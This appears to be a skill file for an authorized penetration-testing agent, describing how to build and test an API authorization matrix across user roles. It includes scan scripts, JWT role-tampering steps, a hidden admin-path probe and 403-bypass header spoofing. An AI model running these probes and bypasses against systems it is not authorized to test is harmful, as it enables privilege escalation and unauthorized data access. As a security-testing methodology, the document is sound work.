---
name: authorization-matrix
description: "Build and validate an authorization matrix mapping every API endpoint to every user role, testing horizontal and vertical access control enforcement, and identifying missing or inconsistent authorization checks."
---

## When to use

- The target application has multiple user roles or privilege levels.
- You need systematic verification that every endpoint enforces proper access control.
- Building a deliverable access control matrix for a VAPT report.

## Inputs

| Input | Detail |
|---|---|
| Endpoint inventory | Complete list of API endpoints (from OpenAPI, crawling, or recon) |
| Role list | All distinct user roles: anonymous, user, moderator, admin, etc. |
| Credentials per role | Valid bearer tokens or login credentials for each role |
| Expected access | Documentation or business logic defining which roles access which endpoints |
| Recording proxy | `curl --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem --proxy http://127.0.0.1:8788` |

## Procedure

### Phase 1 — Enumerate endpoints and roles

1. Collect all API endpoints from OpenAPI spec, prior crawling, or endpoint fuzzing.
2. For each endpoint, record: HTTP method, path, required parameters, description.
3. List all user roles available for testing (minimum: anonymous, authenticated user, admin).
4. Authenticate as each role and capture bearer tokens or session cookies.
5. Verify each credential works by hitting a known-accessible endpoint per role.

### Phase 2 — Build the expected access matrix

6. Create a matrix: rows = endpoints (METHOD + path), columns = roles.
7. For each cell, mark expected access: ALLOW, DENY, or CONDITIONAL.
8. Use documentation, business logic, and common sense:
   - Anonymous: only public/unauthenticated endpoints.
   - User: own resources, standard features.
   - Admin: all resources, management functions.
9. Mark uncertainty: if expected access is unknown, mark as UNKNOWN for testing.

### Phase 3 — Automated matrix validation

10. For each endpoint × role combination, send a request:
    ```
    curl -v --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
      --proxy http://127.0.0.1:8788 \
      -X METHOD 'https://target/endpoint' \
      -H 'Authorization: Bearer ROLE_TOKEN' \
      -H 'Content-Type: application/json'
    ```
11. Record the HTTP status code and response body summary for each probe.
12. Classify actual access:
    - 200/201/202: ACCESS GRANTED
    - 401: NOT AUTHENTICATED
    - 403: FORBIDDEN (access control enforced)
    - 404: NOT FOUND (may or may not be access control)
    - 405: METHOD NOT ALLOWED
13. Rate limit: max 3 requests/second, 2-second pause between role switches.

### Phase 4 — Compare expected vs. actual

14. For each cell, compare expected access (Phase 2) against actual access (Phase 3).
15. Flag discrepancies:
    - **ESCALATION**: Expected DENY but got ACCESS GRANTED — potential privilege escalation.
    - **OVERBLOCK**: Expected ALLOW but got FORBIDDEN — functionality bug (not security, but note it).
    - **AMBIGUOUS**: Got 404 where DENY was expected — may mask access control behind 404.
16. For every ESCALATION finding, verify with a second request and inspect the response body.
17. Confirm it returns real data (not an empty 200 or generic response).

### Phase 5 — Deep testing of flagged cells

18. For each confirmed ESCALATION, test with variations:
    - Different HTTP methods on the same path (GET→POST, POST→PUT, etc.).
    - With and without Content-Type header.
    - With modified token claims if JWT (change role field, change user_id).
    - With token from a different authentication flow.
19. For AMBIGUOUS 404s, test if the endpoint exists for a privileged role to distinguish "not found" from "hidden."
20. Test parameter-level authorization: even if the endpoint is accessible, can the lower role set restricted fields?

### Phase 6 — Document the matrix

21. Produce the final matrix as a table:
    ```
    | Endpoint          | Anon | User | Admin | Finding |
    |-------------------|------|------|-------|---------|
    | GET /api/users    | 401  | 200  | 200   |         |
    | POST /api/admin   | 401  | 403  | 200   |         |
    | GET /api/users/B  | 401  | 200* | 200   | IDOR    |
    ```
22. Mark findings with IDs cross-referenced to the findings list.
23. Include the total coverage: X endpoints × Y roles = Z tests performed.

## Evidence requirements

- Full curl request-response for every ESCALATION finding through recording proxy.
- The complete matrix table in the report.
- Baseline requests showing correct access for comparison.
- 3x reproducibility for each privilege escalation finding.

## Severity classification

| Finding Type | Severity |
|---|---|
| Vertical escalation (user→admin) on state-changing endpoint | Critical |
| Vertical escalation (user→admin) on read-only endpoint | High |
| Horizontal escalation (user→other user) on sensitive data | Critical-High |
| Horizontal escalation on non-sensitive data | Medium |
| Anonymous access to authenticated endpoint | High-Critical |
| Missing authorization on non-sensitive endpoint | Low-Medium |

## Advanced techniques

### Automated matrix generation script

```bash
# Parse OpenAPI spec and test all role×endpoint combinations
SPEC="https://TARGET/openapi.json"
ROLES=("anonymous:" "user:$USER_TOKEN" "admin:$ADMIN_TOKEN")

curl -sS "$SPEC" | jq -r '.paths | to_entries[] | .key as $path |
  .value | to_entries[] | "\(.key | ascii_upcase) \($path)"' | while read METHOD PATH; do
  for ROLE_ENTRY in "${ROLES[@]}"; do
    ROLE="${ROLE_ENTRY%%:*}"
    TOKEN="${ROLE_ENTRY#*:}"
    if [ -z "$TOKEN" ]; then
      AUTH_HEADER=""
    else
      AUTH_HEADER="-H 'Authorization: Bearer $TOKEN'"
    fi
    STATUS=$(eval curl -sS --proxy http://127.0.0.1:8788 \
      --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
      -o /dev/null -w "%{http_code}" -X "$METHOD" $AUTH_HEADER "https://TARGET$PATH")
    echo "$METHOD|$PATH|$ROLE|$STATUS"
    sleep 0.3
  done
done | column -t -s'|'
```

### JWT role tampering for vertical escalation

```bash
# If JWT is used, decode and tamper with role claims
JWT="eyJ..."
# Decode payload
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
# Look for: "role": "user", "is_admin": false, "permissions": [...]

# Common role field names to tamper:
# role, user_role, is_admin, admin, permissions, scope, groups, authorities
# For each — modify the claim and re-sign (if alg:none or weak secret)
```

### Hidden admin path discovery

```bash
# Admin paths often exist but aren't in the spec
for PATH in /admin /api/admin /api/admin/users /api/admin/config \
  /api/internal /api/management /api/actuator /api/debug \
  /api/v1/admin /dashboard/api /console /api/super-admin \
  /api/moderator /api/staff /api/operator; do
  for ROLE in "" "$USER_TOKEN" "$ADMIN_TOKEN"; do
    if [ -z "$ROLE" ]; then
      STATUS=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
        -o /dev/null -w "%{http_code}" "https://TARGET$PATH")
      echo "anon  $PATH → $STATUS"
    else
      STATUS=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
        -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $ROLE" "https://TARGET$PATH")
      echo "auth  $PATH → $STATUS"
    fi
  done
done | grep -v "404"
```

### Bypass techniques for authorization checks

| Technique | Test | Finding if... |
|---|---|---|
| Path case variation | `/api/Admin/Users` vs `/api/admin/users` | Different auth behavior |
| Trailing slash | `/api/admin/` vs `/api/admin` | Bypasses path-based auth |
| Path traversal | `/api/user/../admin/users` | Returns admin data |
| HTTP method override | `POST` with `X-HTTP-Method-Override: DELETE` | Restricted method executes |
| Version downgrade | `/api/v1/admin` vs `/api/v2/admin` | v1 lacks auth check |
| Accept header | `Accept: application/xml` vs `application/json` | Different parser, different auth |
| Parameter pollution | `?role=user&role=admin` | Framework takes last value |
| Content-Type switch | JSON → form-encoded → multipart | Different validation paths |

### 403/401 bypass patterns

```bash
# When getting 403, try these bypass headers
BYPASS_HEADERS=(
  "X-Original-URL: /api/admin/users"
  "X-Rewrite-URL: /api/admin/users"
  "X-Forwarded-For: 127.0.0.1"
  "X-Custom-IP-Authorization: 127.0.0.1"
  "X-Forwarded-Host: localhost"
  "X-Remote-IP: 127.0.0.1"
  "X-Client-IP: 127.0.0.1"
  "X-Real-IP: 127.0.0.1"
)
for HDR in "${BYPASS_HEADERS[@]}"; do
  STATUS=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "%{http_code}" -H "$HDR" \
    -H "Authorization: Bearer $USER_TOKEN" "https://TARGET/api/admin/users")
  echo "$HDR → $STATUS"
done
```

## References

- OWASP Testing Guide: OTG-AUTHZ-002 Testing for Bypassing Authorization Schema
- OWASP ASVS V4: Access Control Verification Requirements
- CWE-285: Improper Authorization
- CWE-862: Missing Authorization
